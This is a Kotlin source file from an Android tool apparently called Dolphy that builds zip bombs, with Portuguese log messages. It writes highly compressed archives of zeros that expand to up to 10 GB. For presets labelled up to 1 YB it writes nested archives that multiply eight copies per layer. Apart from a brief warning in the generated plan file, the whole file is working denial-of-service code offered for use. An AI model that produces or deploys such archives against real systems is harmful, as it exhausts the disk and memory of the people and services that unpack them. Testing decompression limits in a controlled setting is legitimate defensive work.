package com.erikraft.tool.zipbomb

import android.content.ContentValues
import android.content.Context
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.provider.MediaStore
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.withContext
import java.io.BufferedOutputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream
import java.io.OutputStream
import java.math.BigInteger
import java.util.zip.Deflater
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

data class ZipPreset(
    val id: String,
    val title: String,
    val targetLabel: String,
    val targetBytes: BigInteger,
) {
    val isRealGeneration: Boolean
        get() = targetBytes <= BigInteger.valueOf(ZipGenerator.REAL_LIMIT_BYTES)
}

data class GeneratedArchive(
    val displayName: String,
    val displayPath: String,
    val uri: Uri?,
)

/**
 * Builds ZIP archives for the Zip Bomb module.
 *
 * Sizes up to [REAL_LIMIT_BYTES] are written for real: a single deflated entry of zero bytes
 * expands to exactly the requested size, while the archive on disk stays tiny thanks to
 * DEFLATE. Larger presets cannot be materialised on a phone, so the generator writes a small
 * nested demonstration archive (bounded in memory) and records the theoretical target in the
 * log and in a plan entry inside the ZIP.
 */
object ZipGenerator {
    private const val CHUNK = 1 shl 20
    private const val PROGRESS_STEP = 16L * 1024 * 1024
    private const val THEORETICAL_FAN_OUT = 8
    private const val THEORETICAL_LAYERS = 4

    const val REAL_LIMIT_BYTES = 10L * 1024 * 1024 * 1024

    val presets: List<ZipPreset> = listOf(
        preset("light", "Light", "100 MB", 100L),
        preset("medium", "Medium", "1 GB", 1024L),
        preset("heavy", "Heavy", "10 GB", 10L * 1024L),
        preset("extreme", "Extreme", "50 GB", 50L * 1024L),
        preset("mega_extreme", "Mega Extreme", "1 TB", 1024L * 1024L),
        preset("mega_ultra_extreme", "Mega Ultra Extreme", "1 PB", 1024L * 1024L * 1024L),
        preset("giga_extreme", "Giga Extreme", "1 EB", 1024L * 1024L * 1024L * 1024L),
        ZipPreset(
            id = "tera_extreme",
            title = "Tera Extreme",
            targetLabel = "1 ZB",
            targetBytes = BigInteger.valueOf(1024L).pow(7),
        ),
        ZipPreset(
            id = "peta_extreme",
            title = "Peta Extreme",
            targetLabel = "1 YB",
            targetBytes = BigInteger.valueOf(1024L).pow(8),
        ),
    )

    private fun preset(id: String, title: String, label: String, factor: Long): ZipPreset =
        ZipPreset(
            id = id,
            title = title,
            targetLabel = label,
            targetBytes = BigInteger.valueOf(factor).multiply(BigInteger.valueOf(1024L).pow(2)),
        )

    suspend fun generate(
        context: Context,
        preset: ZipPreset,
        onLog: (String) -> Unit,
        onProgress: (written: Long, total: Long, fraction: Float) -> Unit,
    ): Result<GeneratedArchive> = withContext(Dispatchers.IO) {
        runCatching {
            val name = "dolphy-zipbomb-${preset.id}-${System.currentTimeMillis()}.zip"
            val target = openTarget(context, name)
            try {
                if (preset.isRealGeneration) {
                    writeRealArchive(preset, target.stream, onLog, onProgress)
                } else {
                    writeTheoreticalArchive(preset, target.stream, onLog, onProgress)
                }
                target.finish()
                onLog("Arquivo salvo em ${target.displayPath}")
                GeneratedArchive(name, target.displayPath, target.uri)
            } catch (throwable: Throwable) {
                runCatching { target.abort() }
                throw throwable
            }
        }
    }

    private suspend fun writeRealArchive(
        preset: ZipPreset,
        stream: OutputStream,
        onLog: (String) -> Unit,
        onProgress: (Long, Long, Float) -> Unit,
    ) {
        val total = preset.targetBytes.toLong()
        onLog("Modo real: expandindo ${preset.targetLabel} de zeros com DEFLATE.")
        val zip = ZipOutputStream(BufferedOutputStream(stream, 1 shl 16))
        zip.setLevel(Deflater.BEST_COMPRESSION)
        val zeros = ByteArray(CHUNK)
        var written = 0L
        var lastReport = 0L
        try {
            zip.putNextEntry(ZipEntry("dolphy-zero-fill-${preset.id}.bin"))
            while (written < total) {
                currentCoroutineContext().ensureActive()
                val chunk = minOf(zeros.size.toLong(), total - written).toInt()
                zip.write(zeros, 0, chunk)
                written += chunk
                if (written - lastReport >= PROGRESS_STEP || written == total) {
                    lastReport = written
                    onProgress(written, total, written.toDouble().div(total.toDouble()).toFloat())
                }
            }
            zip.closeEntry()
            onLog("Entrada comprimida. Fechando o arquivo…")
            zip.close()
        } catch (throwable: Throwable) {
            // Best-effort close, but never swallow the original failure.
            runCatching { zip.close() }
            throw throwable
        }
    }

    private suspend fun writeTheoreticalArchive(
        preset: ZipPreset,
        stream: OutputStream,
        onLog: (String) -> Unit,
        onProgress: (Long, Long, Float) -> Unit,
    ) {
        onLog("${preset.targetLabel} excede o limite físico do aparelho.")
        onLog("Gerando bomba aninhada demonstrativa (${THEORETICAL_LAYERS} camadas × $THEORETICAL_FAN_OUT cópias)…")
        var layer = buildSeedLayer()
        var expansion = BigInteger.valueOf(CHUNK.toLong())
        repeat(THEORETICAL_LAYERS) { index ->
            currentCoroutineContext().ensureActive()
            layer = wrapLayer(layer, THEORETICAL_FAN_OUT, index + 1)
            expansion = expansion.multiply(BigInteger.valueOf(THEORETICAL_FAN_OUT.toLong()))
            onLog("Camada ${index + 1}: expansão teórica ${formatBytes(expansion)}")
            onProgress((index + 1).toLong(), THEORETICAL_LAYERS.toLong(), (index + 1).toFloat() / THEORETICAL_LAYERS)
        }

        val plan = buildString {
            appendLine("Dolphy Zip Bomb — plano de expansão")
            appendLine("Alvo declarado: ${preset.targetLabel}")
            appendLine("Modo: aninhado demonstrativo (limite físico do aparelho)")
            appendLine("Fan-out: $THEORETICAL_FAN_OUT")
            appendLine("Camadas: $THEORETICAL_LAYERS")
            appendLine("Expansão teórica desta amostra: ${formatBytes(expansion)}")
            appendLine("Tamanho do seed: ${formatBytes(BigInteger.valueOf(CHUNK.toLong()))}")
            appendLine()
            appendLine("AVISO: use apenas em ambiente controlado. Extrair o arquivo")
            appendLine("recursivamente pode esgotar o disco e a memória do dispositivo.")
        }

        val zip = ZipOutputStream(BufferedOutputStream(stream, 1 shl 16), Charsets.UTF_8)
        zip.setLevel(Deflater.BEST_COMPRESSION)
        runCatching { zip.setComment("Dolphy ZipBomb theoretical target ${preset.targetLabel}") }
        try {
            zip.putNextEntry(ZipEntry("PLANO-DE-EXPANSAO.txt"))
            zip.write(plan.toByteArray(Charsets.UTF_8))
            zip.closeEntry()
            zip.putNextEntry(ZipEntry("camada-final.zip"))
            zip.write(layer)
            zip.closeEntry()
            onProgress(1L, 1L, 1f)
            zip.close()
        } catch (throwable: Throwable) {
            runCatching { zip.close() }
            throw throwable
        }
        onLog("Amostra aninhada pronta. Expansão teórica: ${formatBytes(expansion)}.")
    }

    private fun buildSeedLayer(): ByteArray {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zip ->
            zip.setLevel(Deflater.BEST_COMPRESSION)
            zip.putNextEntry(ZipEntry("seed.bin"))
            zip.write(ByteArray(CHUNK))
            zip.closeEntry()
        }
        return out.toByteArray()
    }

    private fun wrapLayer(inner: ByteArray, fanOut: Int, depth: Int): ByteArray {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zip ->
            zip.setLevel(Deflater.BEST_COMPRESSION)
            repeat(fanOut) { copy ->
                zip.putNextEntry(ZipEntry("camada-$depth/copia-$copy.zip"))
                zip.write(inner)
                zip.closeEntry()
            }
        }
        return out.toByteArray()
    }

    private fun openTarget(context: Context, name: String): OutputTarget {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val values = ContentValues().apply {
                put(MediaStore.Downloads.DISPLAY_NAME, name)
                put(MediaStore.Downloads.MIME_TYPE, "application/zip")
                put(
                    MediaStore.Downloads.RELATIVE_PATH,
                    "${Environment.DIRECTORY_DOWNLOADS}/DolphyZipBombs",
                )
                put(MediaStore.Downloads.IS_PENDING, 1)
            }
            val collection = MediaStore.Downloads.getContentUri(MediaStore.VOLUME_EXTERNAL_PRIMARY)
            val uri = context.contentResolver.insert(collection, values)
                ?: error("MediaStore recusou a criação do arquivo.")
            val stream = try {
                context.contentResolver.openOutputStream(uri)
            } catch (throwable: Throwable) {
                runCatching { context.contentResolver.delete(uri, null, null) }
                throw throwable
            } ?: run {
                runCatching { context.contentResolver.delete(uri, null, null) }
                error("Não foi possível abrir o arquivo de destino.")
            }
            return OutputTarget(
                uri = uri,
                displayPath = "Downloads/DolphyZipBombs/$name",
                file = null,
                stream = stream,
                onFinish = {
                    val done = ContentValues().apply { put(MediaStore.Downloads.IS_PENDING, 0) }
                    val rows = context.contentResolver.update(uri, done, null, null)
                    if (rows != 1) error("MediaStore não publicou o arquivo (linhas afetadas: $rows).")
                },
                onAbort = { context.contentResolver.delete(uri, null, null) },
            )
        }

        val directory = File(
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
            "DolphyZipBombs",
        )
        if (!directory.exists() && !directory.mkdirs()) {
            error("Não foi possível criar a pasta de destino.")
        }
        val file = File(directory, name)
        return OutputTarget(
            uri = null,
            displayPath = file.absolutePath,
            file = file,
            stream = FileOutputStream(file),
            onFinish = {},
            onAbort = { runCatching { file.delete() } },
        )
    }

    fun formatBytes(bytes: BigInteger): String {
        val units = listOf("B", "KB", "MB", "GB", "TB", "PB", "EB", "ZB", "YB")
        var value = bytes.toDouble()
        var index = 0
        while (value >= 1024.0 && index < units.lastIndex) {
            value /= 1024.0
            index++
        }
        return "%.1f %s".format(java.util.Locale.US, value, units[index])
    }

    private class OutputTarget(
        val uri: Uri?,
        val displayPath: String,
        val file: File?,
        val stream: OutputStream,
        val onFinish: () -> Unit,
        val onAbort: () -> Unit,
    ) {
        fun finish() {
            runCatching { stream.flush() }
            // Propagate publication failures so generate() can abort instead of reporting success.
            onFinish()
        }

        fun abort() {
            runCatching { stream.close() }
            runCatching { onAbort() }
        }
    }
}
